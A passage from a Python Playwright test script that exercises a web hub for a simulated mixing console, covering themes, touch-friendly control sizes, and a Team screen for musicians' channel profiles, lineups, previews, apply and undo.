        await owner.locator("#themeMsg.bad", has_text="Theme not added").wait_for()
        check("and one that tries to carry a style in a color", await owner.locator("#themes .theme").count() == 2)
        await owner.set_input_files("#themeFile", as_file("sea.json", json.dumps(sea)))
        await owner.locator("#themeMsg", has_text="Added Sea.").wait_for()
        await owner.locator("#themes .theme", has_text="Sea").wait_for()
        check("a theme added from a file is offered beside the others, and is not chosen by being added", [t.strip() for t in await owner.locator("#themes .theme-pick").all_inner_texts()] == ["Dark", "Light", "Sea"] and await owner.locator("#themes input:checked").get_attribute("value") == "dark")
        check("only one added here can be removed", await owner.locator("#themes .theme-choice button").all_inner_texts() == ["Remove"])
        await owner.locator("#themes .theme", has_text="Sea").click()
        await owner.wait_for_function("() => getComputedStyle(document.body).backgroundColor === 'rgb(4, 20, 28)'")
        check("choosing it shows the hub in its colors", True)
        if shots: await owner.screenshot(path=f"{shots}/27c-added-theme.png", full_page=True)
        await owner.get_by_role("button", name="Remove Sea").click()
        await owner.locator("#themeMsg", has_text="Removed.").wait_for()
        await owner.wait_for_function("(was) => getComputedStyle(document.body).backgroundColor === was", arg=dark)
        # The colors change as soon as the hub answers. The list is drawn again a moment after.
        await owner.wait_for_function("() => document.querySelectorAll('#themes .theme').length === 2 && document.querySelector('#themes input:checked')?.value === 'dark'")
        check("removing the one in use puts the hub back in its own colors", await owner.locator("#themes .theme").count() == 2 and await owner.locator("#themes input:checked").get_attribute("value") == "dark")

        # --- A control is tall enough for a finger on a touch screen, and keeps its compact size for a mouse ---
        tall = "(sel) => [...document.querySelectorAll(sel)].filter((e) => e.offsetParent).map((e) => Math.round(e.getBoundingClientRect().height))"
        await owner.set_viewport_size({"width": 390, "height": 844})
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item button.small")
        heights = await owner.evaluate(tall, "#people button.small, #barTabs a, #barExtras a, #barWho, #barHere")
        check("on a touch screen the small buttons and the bar's links are at least 44 px tall", len(heights) > 5 and min(heights) >= 44, str(sorted(set(heights))))
        if shots: await owner.screenshot(path=f"{shots}/30-touch-people.png", full_page=True)
        await owner.goto(base + "/s/canvas")
        tv = owner.frame_locator("#screen")
        await tv.locator("#board").wait_for(timeout=10000)
        heights = await tv.locator("body").evaluate("(b, sel) => [...b.querySelectorAll(sel)].filter((e) => e.offsetParent).map((e) => Math.round(e.getBoundingClientRect().height))", "header button, #layouts button, #pages button")
        check("and so are a screen's own", len(heights) > 0 and min(heights) >= 44, str(sorted(set(heights))))
        if shots: await owner.screenshot(path=f"{shots}/30b-touch-canvas.png")
        desk_ctx = await b.new_context(viewport={"width": 1280, "height": 900}); desk = await desk_ctx.new_page()
        await desk.goto(base + "/signin"); await desk.wait_for_selector("#go")
        await desk.fill("#name", "Evan"); await desk.fill("#secret", OWNER_PIN); await desk.click("#go")
        await desk.wait_for_url(lambda u: "/signin" not in u); await desk.goto(base + "/admin/people"); await desk.wait_for_selector("#people .item button.small")
        heights = await desk.evaluate(tall, "#people button.small")
        check("with a mouse they stay compact", len(heights) > 0 and max(heights) < 44, str(sorted(set(heights))))
        await desk_ctx.close()

        # --- The page holds still while nothing changes, so a tap is never lost to a button being built again ---
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item button.small")
        await owner.wait_for_timeout(500)
        await owner.evaluate("() => { window.kept = [...document.querySelectorAll('#people button, #roles button, #newRole, #barTabs a')]; }")
        await owner.wait_for_timeout(9000)  # the page asks the hub every 4 seconds
        held = await owner.evaluate("() => [window.kept.length, window.kept.filter((b) => b.isConnected).length]")
        check("every button is the same button after the page has asked the hub twice", held[0] > 5 and held[0] == held[1], str(held))
        r = await admin("/admin/api/person", {"name": "Late Arrival"})
        try:
            await owner.locator("#people .item h3", has_text="Late Arrival").wait_for(timeout=10000); ok = True
        except Exception: ok = False
        check("and a change made somewhere else still arrives by itself", r.get("ok") is True and ok, str(r))

        # --- Team: parts, people, a profile as a save slot under a person, and a lineup put on the board ---
        await admin("/admin/api/screen/connections", {"id": "team", "drivers": ["sim-console"], "confirm": OWNER_PIN})
        # It is used at a desk first, so that is where it is tried first.
        phone_size = owner.viewport_size
        await owner.set_viewport_size({"width": 1500, "height": 950})
        await owner.goto(base + "/s/team"); await owner.wait_for_timeout(1200)
        tf = next((f for f in owner.frames if "/screens/team/" in f.url), None)
        check("the Team screen opens", tf is not None)
        if tf:
            IN3, IN7, IN5 = "console/input/3/", "console/input/7/", "console/input/5/"
            async def board_has(want):
                for _ in range(60):
                    held = await state("sim-console")
                    if all(held.get(k) == v for k, v in want.items()): return True
                    await owner.wait_for_timeout(100)
                return False
            async def named(field, text):
                await tf.locator(field).fill(text); await tf.locator(field).press("Tab")
                await tf.locator("#tree .node button", has_text=text).first.wait_for()
            tree = lambda: tf.locator("#tree .node").evaluate_all("els => els.map(e => [e.dataset.type, e.querySelector('button').textContent, e.style.paddingLeft])")
            # Input 3 and input 5 are each given a sound, as someone at the board would.
            sound = {IN3 + "mute": True, IN3 + "fader": -5, IN3 + "own/eq/low-gain": "4.2", IN3 + "own/eq/model": "VINTAGE", IN3 + "preamp/gain": 12.5, IN3 + "preamp/phantom": True, IN5 + "own/eq/low-gain": "-2", IN5 + "own/dynamics/on": "1"}
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90001 }, '*')", sound)
            check("two inputs have a sound to keep", await board_has(sound))
            # The tree: Guitars with Electric inside it, Vocals, and two people.
            await tf.locator("#addPart").click(); await named("#partName", "Guitars")
            await tf.locator("#partAdd").click(); await named("#partName", "Electric")
            await tf.locator("#addPart").click(); await named("#partName", "Vocals")
            await tf.locator("#byPerson").click()
            await tf.locator("#addPerson").click(); await named("#personName", "Sam")
            await tf.locator("#addPerson").click(); await named("#personName", "Alex")
            await tf.locator("#byPart").click()
            check("parts are a tree, one inside another", await tree() == [["part", "Guitars", "0px"], ["part", "Electric", "16px"], ["part", "Vocals", "0px"]], str(await tree()))
            cols = [await tf.locator(s).bounding_box() for s in ("#treeCard", "#middle", "#lineupCard")]
            check("at a desk the team is on the left, what is selected in the middle and the lineup on the right", cols[0]["x"] + cols[0]["width"] <= cols[1]["x"] and cols[1]["x"] + cols[1]["width"] <= cols[2]["x"] and cols[2]["x"] + cols[2]["width"] <= 1500, str(cols))
            # A profile is a save slot under a person, tagged with a part. Sam's guitar is read from input 3.
            await tf.locator("#tree .node button", has_text="Electric").click()
            await tf.locator("#partProfile").click()
            await tf.locator("#makePerson").select_option(label="Sam")
            check("a profile made from a part is already tagged with it", await tf.locator("#makePart").evaluate("s => s.selectedOptions[0].textContent.trim()") == "Electric")
            await tf.locator("#makeName").fill("White Schecter")
            check("nothing is read until something is picked", await tf.locator("#makeRead").is_disabled() and "Choose what to read" in await tf.locator("#makeGroups").inner_text())
            await tf.locator("#makeInputs button[data-n='3']").click()
            await tf.locator("#makeGroups label", has_text="eq").wait_for()
            check("inputs are picked by number, each with its name, and the button says what will be read", await tf.locator("#makeInputs button").count() == 48 and "Input 3" in await tf.locator("#makeInputs button[data-n='3']").inner_text() and await tf.locator("#makeEars button").count() == 16 and await tf.locator("#makeRead").inner_text() == "Read input 3")
            groups = [t.strip() for t in await tf.locator("#makeGroups label").all_inner_texts()]
            checked = await tf.locator("#makeGroups input:checked").evaluate_all("els => els.map(e => e.value)")
            check("the groups offered are the ones the board has for that input, its own under its own names", groups == ["Mute and fader (2)", "Sends (64)", "Gain and phantom power (2)", "dynamics (2)", "eq (3)", "strip (1)"], str(groups))
            check("how a channel sounds is kept unless unchecked; its level and its preamp only when asked for", checked == ["own/dynamics", "own/eq", "own/strip"], str(checked))
            await tf.locator("#makeGroups label", has_text="Mute and fader").locator("input").check()
            await tf.locator("#makeGroups label", has_text="Gain and phantom power").locator("input").check()
            await tf.locator("#makeRead").click()
            await tf.locator("#oneName", has_text="White Schecter").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            check("reading keeps the settings of the checked groups, and changes nothing on the board", "from input 3" in read and "10 settings" in read and await board_has(sound), read)
            g1, g2 = await tf.locator("#groups details").nth(0).bounding_box(), await tf.locator("#groups details").nth(1).bounding_box()
            check("its settings are laid out in columns, every group open", g1["y"] == g2["y"] and g2["x"] > g1["x"] and await tf.locator("#groups details[open]").count() == 5, f"{g1} {g2}")
            # A second guitar for Sam, and a vocal read from input 5, each made from the person.
            for name, part, source in (("Black G&L", "Electric", "3"), ("Lead vocal", "Vocals", "5")):
                await tf.locator("#byPerson").click()
                await tf.locator("#tree .node.person button", has_text="Sam").click()
                await tf.locator("#personProfile").click()
                await tf.locator("#makePart").select_option(label=part) if part == "Vocals" else await tf.locator("#makePart").select_option(index=2)
                await tf.locator("#makeName").fill(name); await tf.locator(f"#makeInputs button[data-n='{source}']").click()
                await tf.locator("#makeGroups label", has_text="eq").wait_for()
                await tf.locator("#makeRead").click()
                await tf.locator("#oneName", has_text=name).wait_for()
            check("by person, each person has all of their profiles, each saying its part and which is usual", await tf.locator("#tree .node").evaluate_all("els => els.map(e => [e.dataset.type, e.querySelector('button').textContent, e.querySelector('.tag')?.textContent || ''])") == [["person", "Alex", ""], ["person", "Sam", ""], ["profile", "Black G&L", "Electric · usual"], ["profile", "Lead vocal", "Vocals · usual"], ["profile", "White Schecter", "Electric"]])
            await tf.locator("#byPart").click()
            check("by part, a person is under every part they have a profile for, and nobody else is", [r[:2] for r in await tree()] == [["part", "Guitars"], ["part", "Electric"], ["person", "Sam"], ["profile", "Black G&L"], ["profile", "White Schecter"], ["part", "Vocals"], ["person", "Sam"], ["profile", "Lead vocal"]], str(await tree()))
            # The usual profile is the one a person is queued with.
            await tf.locator("#tree .node.profile button", has_text="White Schecter").click()
            await tf.locator("#usual").check()
            await tf.locator("#tree .node.profile", has_text="White Schecter").locator(".tag", has_text="usual").wait_for()
            # Who is on: Sam under Electric queues the usual guitar, and Sam under Vocals the vocal.
            await tf.locator("#tree .node.person").nth(0).locator("input").check()
            await tf.locator("#queue .item").first.wait_for()
            await tf.locator("#tree .node.person").nth(1).locator("input").check()
            await tf.locator("#queue .item").nth(1).wait_for()
            lineup = lambda: tf.locator("#queue .item").evaluate_all("els => els.map(e => [e.querySelector('b').textContent, e.querySelector('.dim').textContent, e.querySelector('select').value])")
            check("checking a person under a part queues their usual profile for it, headed for the input it was read from", await lineup() == [["White Schecter", "Sam · Electric", "3"], ["Lead vocal", "Sam · Vocals", "5"]], str(await lineup()))
            # Swapping: another of Sam's guitars takes the place of the first, and nothing else moves.
            await tf.locator("#tree .node.profile", has_text="Black G&L").locator("input").check()
            await tf.locator("#queue .item b", has_text="Black G&L").wait_for()
            check("one person has one profile on for a part: checking another takes its place", await lineup() == [["Black G&L", "Sam · Electric", "3"], ["Lead vocal", "Sam · Vocals", "5"]] and not await tf.locator("#tree .node.profile", has_text="White Schecter").locator("input").is_checked(), str(await lineup()))
            await tf.locator("#tree .node.profile", has_text="White Schecter").locator("input").check()
            await tf.locator("#queue .item b", has_text="White Schecter").wait_for()
            # Headed for other inputs this time: the guitar on 7, and the vocal on 7 too, which is pointed out.
            await tf.locator("#queue .item", has_text="White Schecter").locator("select").select_option("7")
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").select_option("7")
            await tf.locator("#clashes .note").wait_for()
            check("two profiles headed for one input are pointed out", "input 7" in await tf.locator("#clashes").inner_text())
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").select_option("8")
            await tf.locator("#clashes .note").wait_for(state="detached")
            # Everyone who is on, asked about first and then put on the board together.
            await tf.locator("#previewAll").click()
            await tf.locator("#allSummary").wait_for()
            said = await tf.locator("#allSummary").inner_text()
            rows = [t.strip() for t in await tf.locator("#queue .item .result").all_inner_texts()]
            check("Preview all says what would change for everyone who is on, profile by profile, and sends nothing", said == "8 settings would change for 2 profiles." and rows == ["6 settings would change, 2 need care.", "2 settings would change."] and (await state("sim-console")).get(IN7 + "mute") is False, said + " " + str(rows))
            check("and that some of it needs care", "2 settings need care" in await tf.locator("#allCareful").inner_text())
            if shots: await owner.screenshot(path=f"{shots}/30-team-lineup.png", full_page=True)
            await tf.locator("#applyAll").click()
            await tf.locator("#allApplied").wait_for()
            on_board = {IN7 + "mute": True, IN7 + "fader": -5, IN7 + "own/eq/low-gain": "4.2", IN7 + "own/eq/model": "VINTAGE", IN7 + "preamp/gain": 12.5, IN7 + "preamp/phantom": True, "console/input/8/own/eq/low-gain": "-2", "console/input/8/own/dynamics/on": "1"}
            check("Apply puts every queued profile on the input it is headed for", (await tf.locator("#allApplied").inner_text()).startswith("Set 8 settings for 2 profiles") and await board_has(on_board))
            await tf.locator("#undoAll").click()
            await tf.locator("#allUndone").wait_for()
            was = {IN7 + "mute": False, IN7 + "fader": -90, IN7 + "own/eq/low-gain": "0", IN7 + "own/eq/model": "STD", IN7 + "preamp/gain": 0, IN7 + "preamp/phantom": False, "console/input/8/own/eq/low-gain": "0", "console/input/8/own/dynamics/on": "0"}
            check("Undo all puts every one of those settings back", "Put back 8 settings" in await tf.locator("#allUndone").inner_text() and await board_has(was))
            # On a board that is read-only, Preview all still answers and nothing can be applied.
            await admin("/admin/api/driver/mode", {"id": "sim-console", "mode": "listen", "confirm": OWNER_PIN})
            await tf.locator("#previewAll").click()
            await tf.locator("#allHeld").wait_for()
            check("on a read-only board the lineup can still be previewed, and Apply is not on offer", "Read-only" in await tf.locator("#allHeld").inner_text() and await tf.locator("#applyAll").is_disabled())
            await admin("/admin/api/driver/mode", {"id": "sim-console", "mode": "act", "confirm": OWNER_PIN})
            # One profile by itself: a setting left out, a preview, apply and undo.
            await tf.locator("#tree .node.profile button", has_text="White Schecter").click()
            await tf.locator("#groups details", has_text="eq").locator(".settings label", has_text="model").click()
            await tf.locator("#oneRead", has_text="1 not put back").wait_for()
            check("a profile that is on is headed for where the lineup says", await tf.locator("#places select").evaluate_all("els => els.map(e => e.value)") == ["7"])
            await tf.locator("#preview").click()
            await tf.locator("#previewSummary").wait_for()
            said = await tf.locator("#previewSummary").inner_text(); changes = await tf.locator("#previewChanges").inner_text(); careful = await tf.locator("#previewCareful").inner_text()
            check("one profile's preview shows each setting as it is and would be, and what needs care with why", said.startswith("5 settings would change on input 7 (Input 7)") and "4 already match" in said and "0 → 4.2" in changes and "Off → On" in changes and "VINTAGE" not in changes and "48 volts" in careful, said)
            await tf.locator("#apply").click(); await tf.locator("#applied").wait_for()
            check("Apply sends what the preview showed, and the setting left out stays as it was", await board_has({IN7 + "mute": True, IN7 + "own/eq/low-gain": "4.2", IN7 + "own/eq/model": "STD"}))
            await tf.locator("#undo").click(); await tf.locator("#undone").wait_for()
            check("Undo puts back what those settings were", await board_has({IN7 + "mute": False, IN7 + "own/eq/low-gain": "0"}))
            # Read again after the sound changed at the board: the difference, kept as a new version.
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90002 }, '*')", {IN3 + "own/eq/low-gain": "1"})
            await board_has({IN3 + "own/eq/low-gain": "1"})
            await tf.locator("#places select[data-in='1']").select_option("3")
            await tf.locator("#again").click(); await tf.locator("#againSummary").wait_for()
            differs = await tf.locator("#againOut").inner_text()
            check("reading again shows what differs from what was saved", "1 setting differs on input 3 (Input 3)" in differs and "4.2 → 1" in differs, differs)
            await tf.locator("#againLabel").fill("Brighter"); await tf.locator("#againSave").click()
            await tf.locator("#older .row").first.wait_for()
            check("saved as a new version, the one before is kept and can be gone back to", "Use this one" in await tf.locator("#older").inner_text() and "1 not put back" in await tf.locator("#oneRead").inner_text())
            if shots: await owner.screenshot(path=f"{shots}/31-team-profile.png", full_page=True)
            # What a profile holds can be changed by hand: a value is pressed and typed over.
            LOW = "in/1/own/eq/low-gain"
            to = await tf.locator("#places select[data-in='1']").input_value()
            check("each setting says where it lives on the board", await tf.locator(f"#groups label[for='set-{LOW}']").get_attribute("title") == f"console/input/{to}/own/eq/low-gain")
            check("with nothing changed by hand, nothing is waiting to be kept", await tf.locator("#editsBar").is_hidden())
            await tf.locator(f"#groups button.value[data-name='{LOW}']").click()
            await tf.locator("#groups input.value").fill("4"); await tf.locator("#groups input.value").press("Enter")
            await tf.locator("#editsBar").wait_for()
            cell = tf.locator(f"#groups button.value[data-name='{LOW}']")
            check("a value typed over is shown as changed, with what was saved a hover away", await cell.inner_text() == "4" and "edited" in await cell.get_attribute("class") and await cell.get_attribute("title") == "Changed here. Saved as 1." and (await tf.locator("#editsSaid").inner_text()).startswith("1 value changed here and not kept yet."))
            muted = await tf.locator("#groups button.value[data-name='in/1/mute']").inner_text()
            await tf.locator("#groups button.value[data-name='in/1/mute']").click()
            await tf.locator("#editsSaid", has_text="2 values changed").wait_for()
            check("a switch turns over when pressed", [muted, await tf.locator("#groups button.value[data-name='in/1/mute']").inner_text()] in (["On", "Off"], ["Off", "On"]))
            await tf.locator("#groups button.value[data-name='in/1/fader']").click()
            await tf.locator("#groups input.value").fill("loud"); await tf.locator("#groups input.value").press("Enter")
            check("what is typed for a number has to be a number, or nothing changes", await tf.locator("#groups button.value[data-name='in/1/fader']").inner_text() == "-5" and (await tf.locator("#editsSaid").inner_text()).startswith("2 values changed"))
            await tf.locator("#groups button.value[data-name='in/1/fader']").click()
            await tf.locator("#groups input.value").fill("-2"); await tf.locator("#groups input.value").press("Escape")
            check("Escape leaves a value as it was", await tf.locator("#groups button.value[data-name='in/1/fader']").inner_text() == "-5")
            await tf.locator("#editsDrop").click()
            await tf.locator("#editsBar").wait_for(state="hidden")
            check("Discard puts every value back to what was saved", await tf.locator(f"#groups button.value[data-name='{LOW}']").inner_text() == "1" and await tf.locator("#groups button.value[data-name='in/1/mute']").inner_text() == muted)
            await tf.locator(f"#groups button.value[data-name='{LOW}']").click()
            await tf.locator("#groups input.value").fill("4"); await tf.locator("#groups input.value").press("Enter")
            await tf.locator("#editsLabel").fill("By hand"); await tf.locator("#editsSave").click()
            await tf.locator("#oneRead", has_text="By hand").wait_for()
            check("a version made by hand says so, and where it had been read from", (await tf.locator("#oneRead").inner_text()).startswith("Changed by hand ") and ", after being read from input 3, By hand." in await tf.locator("#oneRead").inner_text(), await tf.locator("#oneRead").inner_text())
            cell = tf.locator(f"#groups button.value[data-name='{LOW}']")
            check("kept, it is a new version with the one before still there", await cell.inner_text() == "4" and "edited" not in await cell.get_attribute("class") and await tf.locator("#older .row").count() == 2 and await tf.locator("#editsBar").is_hidden())
            # Settings are copied from one place to another of its kind: here one guitar's EQ onto the other.
            await tf.locator("#groups details[data-group='in/1/own/eq'] summary button", has_text="Copy").click()
            await tf.locator("#clipNote").wait_for()
            note = " ".join((await tf.locator("#clipSaid").inner_text()).split())
            check("a group is copied, and the screen says what is held and where it can go", note.startswith("Copied eq of Input 3 Input 3, from White Schecter: 3 settings. Paste puts them on an input of this profile or any other."), note)
            check("copying a group does not open or close it", await tf.locator("#groups details[data-group='in/1/own/eq'][open]").count() == 1)
            await tf.locator("#closeAll").click()
            shut = await tf.locator("#groups details[open]").count()
            await tf.locator("#openAll").click()
            check("every group is closed or opened at once", shut == 0 and await tf.locator("#groups details[open]").count() == await tf.locator("#groups details").count())
            await tf.locator("#tree .node.profile button", has_text="Black G&L").click()
            await tf.locator("#oneName", has_text="Black G&L").wait_for()
            await tf.locator("#groups .placeRow .paste").click()
            await tf.locator("#editsBar").wait_for()
            cell = tf.locator(f"#groups button.value[data-name='{LOW}']")
            check("pasted on the other profile's input, it is a change waiting to be kept there", await cell.inner_text() == "4" and "edited" in await cell.get_attribute("class"), await tf.locator("#editsSaid").inner_text())
            await tf.locator("#editsSave").click()
            await tf.locator("#older .row").first.wait_for()
            check("and kept as a new version of that profile", await tf.locator(f"#groups button.value[data-name='{LOW}']").inner_text() == "4" and await tf.locator("#editsBar").is_hidden())
            await tf.locator("#clipDrop").click()
            check("Forget lets go of what was copied, and there is nothing to paste", await tf.locator("#clipNote").is_hidden() and await tf.locator("#groups .paste").count() == 0)
            if shots: await owner.screenshot(path=f"{shots}/39-team-edit.png", full_page=True)
            await tf.locator("#tree .node.profile button", has_text="White Schecter").click()
            await tf.locator("#oneName", has_text="White Schecter").wait_for()
            # A profile is everything that is one person's for a part: here two inputs, and the mix in the bus
            # they hear. Someone at the board sets the keys' sound and what is in that mix.
            # Sam's vocal is on input 8, as the lineup has it, and is in that mix too.
            IN1, IN8, IN9, IN11, IN12, IN13, IN14 = (f"console/input/{n}/" for n in (1, 8, 9, 11, 12, 13, 14))
            mix = {IN11 + "bus/5/level": -6, IN12 + "bus/5/level": -8, IN1 + "bus/5/level": -20, IN1 + "bus/5/on": False, IN8 + "bus/5/level": -12, IN11 + "own/eq/low-gain": "3"}
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90003 }, '*')", mix)
            check("two more inputs have a sound, and a bus has a mix", await board_has(mix))
            await tf.locator("#byPerson").click()
            await tf.locator("#tree .node.person button", has_text="Alex").click()
            await tf.locator("#personProfile").click()
            await tf.locator("#makePart").select_option(label="Vocals"); await tf.locator("#makeName").fill("Keys")
            for n in ("11", "12"): await tf.locator(f"#makeInputs button[data-n='{n}']").click()
            await tf.locator("#makeEars button[data-n='5']").click()
            await tf.locator("#makeGroups label", has_text="Sends into the ears").wait_for()
            await tf.locator("#makeRead", has_text="Read 2 inputs and bus 5").wait_for()
            groups = [t.strip() for t in await tf.locator("#makeGroups label").all_inner_texts()]
            checked = await tf.locator("#makeGroups input:checked").evaluate_all("els => els.map(e => e.value)")
            check("with two inputs and a bus picked, each group is offered once for all of it, the mix among them", groups == ["Mute and fader (4)", "Sends (120)", "Sends into the ears (200)", "Gain and phantom power (4)", "dynamics (4)", "eq (6)", "strip (2)", "Bus mute and fader (2)", "Bus dynamics (2)", "Bus eq (3)", "Bus strip (1)"], str(groups))
            check("and the mix in their ears, with how the bus itself is set, is kept unless unchecked", checked == ["ears", "own/dynamics", "own/eq", "own/strip", "bus-own/dynamics", "bus-own/eq", "bus-own/strip"], str(checked))
            if shots: await owner.screenshot(path=f"{shots}/33-team-new-profile.png", full_page=True)
            await tf.locator("#makeRead").click()
            await tf.locator("#oneName", has_text="Keys").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            heads = await tf.locator("#groups h3.place").all_inner_texts()
            check("it holds both inputs and every input's send into that bus", "from inputs 11 and 12 and bus 5" in read and "218 settings" in read, read)
            check("its settings are shown under each input and the bus", [" ".join(h.split()) for h in heads] == ["Input 11 Input 11", "Input 12 Input 12", "Bus 5 Bus 5"], str(heads))
            check("a send from an input nobody is on is called by that input's number and name, in a long group that starts closed", "1 Input 1 level-20" in await tf.locator("#groups details[data-group='ear/1/ears/number']").text_content() and await tf.locator("#groups details[data-group='ear/1/ears/number'][open]").count() == 0)
            people = " ".join((await tf.locator("#groups details[data-group='ear/1/ears/person']").inner_text()).split())
            anyone = " ".join((await tf.locator("#groups details[data-group='ear/1/ears/part']").inner_text()).split())
            check("a send from an input somebody is on is kept against that person and their part", "Sam, Vocals level -12" in people and "Sam, Electric level -90" in people and "Input" not in people, people)
            check("and once more for anyone on that part, for someone new to start from", "Vocals level -12" in anyone and "Sam" not in anyone, anyone)
            labels = [t.split("\n")[0].strip() for t in await tf.locator("#places label").all_inner_texts()]
            check("where it goes is chosen for each input and bus it holds", labels == ["Input, was 11", "Input, was 12", "Ears"] and await tf.locator("#places select").evaluate_all("els => els.map(e => e.value)") == ["11", "12", "5"], str(labels))
            # This week the keys are on inputs 13 and 14, and that person hears bus 6.
            await tf.locator("#places select[data-in='1']").select_option("13")
            await tf.locator("#places select[data-in='2']").select_option("14")
            await tf.locator("#places select[data-ear='1']").select_option("6")
            await tf.locator("#preview").click(); await tf.locator("#previewSummary").wait_for()
            said = await tf.locator("#previewSummary").inner_text(); changes = " ".join((await tf.locator("#previewChanges").inner_text()).split())
            check("its preview says what would change on every one of them", said == "6 settings would change on input 13 (Input 13), input 14 (Input 14) and bus 6. 196 already match.", said)
            check("under the input or bus each is on", "Input 13 Input 13 Sends into the ears bus 6 level -90 → -6" in changes and "Input 14 Input 14 Sends into the ears bus 6 level -90 → -8" in changes and "From people Sam, Vocals (input 8) level -90 → -12" in changes and "From the other inputs 1 Input 1 level -90 → -20 1 Input 1 on On → Off" in changes, changes)
            if shots: await owner.screenshot(path=f"{shots}/34-team-mix.png", full_page=True)
            await tf.locator("#apply").click(); await tf.locator("#applied").wait_for()
            moved = {IN13 + "bus/6/level": -6, IN14 + "bus/6/level": -8, IN1 + "bus/6/level": -20, IN1 + "bus/6/on": False, IN8 + "bus/6/level": -12, IN13 + "own/eq/low-gain": "3"}
            check("Apply puts the sound on the new inputs and the mix in the new bus, their own inputs' sends with them", await board_has(moved) and (await state("sim-console")).get(IN11 + "bus/6/level") == -90, await tf.locator("#applied").inner_text())
            await tf.locator("#undo").click(); await tf.locator("#undone").wait_for()
            check("and Undo puts all of it back", "Put back 6 settings" in await tf.locator("#undone").inner_text() and await board_has({IN8 + "bus/6/level": -90, IN13 + "bus/6/level": -90, IN14 + "bus/6/level": -90, IN1 + "bus/6/level": -90, IN1 + "bus/6/on": True, IN13 + "own/eq/low-gain": "0"}))
            # On the lineup it is headed for as many inputs and buses as it holds.
            await tf.locator("#tree .node.profile", has_text="Keys").locator("input").check()
            await tf.locator("#queue .item", has_text="Keys").wait_for()
            check("queued, it has a place to choose for each input and bus, starting where it was read from", await tf.locator("#queue .item", has_text="Keys").locator("select").evaluate_all("els => els.map(e => e.value)") == ["11", "12", "5"])
            await tf.locator("#queue .item", has_text="Keys").locator("select[data-in='2']").select_option("8")
            await tf.locator("#clashes .note").wait_for()
            check("and any of its inputs that something else is headed for is pointed out", "input 8" in await tf.locator("#clashes").inner_text())
            await tf.locator("#queue .item", has_text="Keys").locator("select[data-in='2']").select_option("12")
            await tf.locator("#clashes .note").wait_for(state="detached")
            # A person's level in somebody's ears follows the person. This week Sam sings on input 9, and
            # someone with no profile of their own yet is on input 8.
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").select_option("9")
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").evaluate("e => e.blur()")
            await tf.locator("#queue .item", has_text="Keys").locator("button.plain").click()
            await tf.locator("#places select[data-ear='1']").select_option("6")
            await tf.locator("#preview").click(); await tf.locator("#previewSummary").wait_for()
            changes = " ".join((await tf.locator("#previewChanges").inner_text()).split())
            check("Sam's level goes to the input Sam is on now, and the input Sam left is not touched", "Sam, Vocals (input 9) level -90 → -12" in changes and "input 8" not in changes and "8 Input 8" not in changes, changes)
            # Read again with Sam's level changed where Sam is now: it is Sam's level that differs.
            await tf.locator("#places select[data-ear='1']").select_option("5")
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90004 }, '*')", {IN9 + "bus/5/level": -15})
            await board_has({IN9 + "bus/5/level": -15})
            await tf.locator("#again").click(); await tf.locator("#againSummary").wait_for()
            diff = " ".join((await tf.locator("#againOut").inner_text()).split())
            check("reading the mix again keeps the new level against Sam, and against the part", "Sam, Vocals level -12 → -15" in diff and "For anyone on a part Vocals level -12 → -15" in diff, diff)
            check("and what input 8 holds now is kept by its number, with nobody on it", "8 Input 8 level – → -12" in diff, diff)
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90005 }, '*')", {IN9 + "bus/5/level": -90})
            await board_has({IN9 + "bus/5/level": -90})
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").select_option("8")
            await tf.locator("#queue .item", has_text="Lead vocal").locator("select").evaluate("e => e.blur()")
            # After a rehearsal: everyone who is on is compared with the board in one go, and kept in one go.
            # The keys were brightened, and Sam's vocal was turned up in the ears of whoever plays them.
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90006 }, '*')", {IN11 + "own/eq/low-gain": "5", IN8 + "bus/5/level": -9})
            await board_has({IN11 + "own/eq/low-gain": "5", IN8 + "bus/5/level": -9})
            await tf.locator("#compareAll").click(); await tf.locator("#compareSummary").wait_for()
            summary = await tf.locator("#compareSummary").inner_text()
            keys_said = await tf.locator("#queue .item", has_text="Keys").locator(".result").inner_text()
            differing = await tf.locator("#queue .item .result", has_text="from what is saved").count()
            check("Compare all says for each profile that is on how far the board is from what is saved", keys_said == "3 settings differ from what is saved." and summary.startswith(f"{differing} of 3 profiles differ") and differing >= 1, f"{summary} | {keys_said}")
            await tf.locator("#allLabel").fill("After rehearsal")
            check("and offers to keep every one that differs", await tf.locator("#saveAll").inner_text() == f"Save {differing} new version{'s' if differing != 1 else ''}")
            await tf.locator("#saveAll").click(); await tf.locator("#allSaved").wait_for()
            check("each is saved as a new version, and says so", f"Saved {differing} new version" in await tf.locator("#allSaved").inner_text() and await tf.locator("#queue .item", has_text="Keys").locator(".result").inner_text() == "Saved as a new version.")
            check("the profile that is open shows its new version, with the one before it kept", "After rehearsal" in await tf.locator("#oneRead").inner_text() and await tf.locator("#older .row").count() == 1, await tf.locator("#oneRead").inner_text())
            await tf.locator("#compareAll").click(); await tf.locator("#compareSummary", has_text="Nothing differs").wait_for()
            check("compared again, the board has everyone as they are saved", await tf.locator("#queue .item .result", has_text="The board has it as saved.").count() == 3)
            if shots: await owner.screenshot(path=f"{shots}/36-team-compare-all.png", full_page=True)
            # A profile can be far more than one document holds: sixteen inputs with everything about them, and
            # eight buses with every input's send into each. Two versions of that are kept in pages.
            async def kept():
                return await tf.evaluate("""() => new Promise((done) => {
                    const ref = 99000 + Math.floor(Math.random() * 900);
                    addEventListener('message', function on(e) {
                        if (e.data?.type !== 'docs' || e.data.ref !== ref) return;
                        removeEventListener('message', on);
                        done(e.data.docs.map((d) => [d.id, d.doc.kind, d.doc.profile || '', new TextEncoder().encode(JSON.stringify(d.doc)).length, (d.doc.versions || []).length]));
                    });
